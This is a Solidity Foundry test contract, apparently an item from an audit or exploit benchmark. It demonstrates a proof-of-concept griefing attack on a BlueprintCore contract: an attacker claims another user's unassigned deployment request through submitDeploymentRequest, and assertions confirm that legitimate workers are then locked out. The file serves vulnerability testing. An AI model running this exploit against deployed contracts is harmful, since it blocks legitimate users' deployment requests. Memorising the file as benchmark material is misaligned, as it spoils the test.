// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_108_L08_r1 is ExhibitHarness {
    function _setupWhitelistedUser(address user, MockERC721 nft, uint256 tokenId) private {
        blueprint.addWhitelistAddress(user);
        nft.mint(user, tokenId);
    }

    function _createAgentAs(address user, bytes32 pid, uint256 tokenId) private returns (bytes32 requestID) {
        vm.startPrank(user);
        requestID =
            blueprint.createAgentWithWhitelistUsers(pid, "cHJvcG9zYWw=", address(0), "https://app.crestal.network", tokenId);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim1 = vm.addr(0xB0B1);
        address victim2 = vm.addr(0xB0B2);
        address legitWorker = vm.addr(0x5EED);
        address attacker = vm.addr(0xA77AC);

        _setupWhitelistedUser(victim1, nft, 1);
        _setupWhitelistedUser(victim2, nft, 2);

        bytes32 pid1 = keccak256("project-victim1");
        bytes32 pid2 = keccak256("project-victim2");
        bytes32 req1 = _createAgentAs(victim1, pid1, 1);
        bytes32 req2 = _createAgentAs(victim2, pid2, 2);

        // Before attack: legitimate worker can claim a fresh request
        bytes memory data1 = abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid1, req1));
        vm.startPrank(legitWorker);
        bool okBefore = _probe("claimDeployment", address(blueprint), data1);
        vm.stopPrank();
        assertTrue(okBefore, "legit worker could not claim before attack");

        // Attack: malicious worker claims the second (unassigned) request and will never prove deployment
        vm.startPrank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);
        vm.stopPrank();

        BlueprintCore.DeploymentStatus memory ds = blueprint.requestDeploymentStatus(req2);
        assertEq(uint8(ds.status), uint8(BlueprintCore.Status.Pickup), "request not picked up");
        assertEq(ds.deployWorkerAddr, attacker, "request not bound to attacker");

        // After attack: legitimate worker can no longer claim the attacker-held request
        bytes memory data2 = abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, req2));
        vm.startPrank(legitWorker);
        bool okAfter = _probe("claimDeployment", address(blueprint), data2);
        vm.stopPrank();
        assertFalse(okAfter, "legit worker still able to claim attacker-held request");
    }
}
```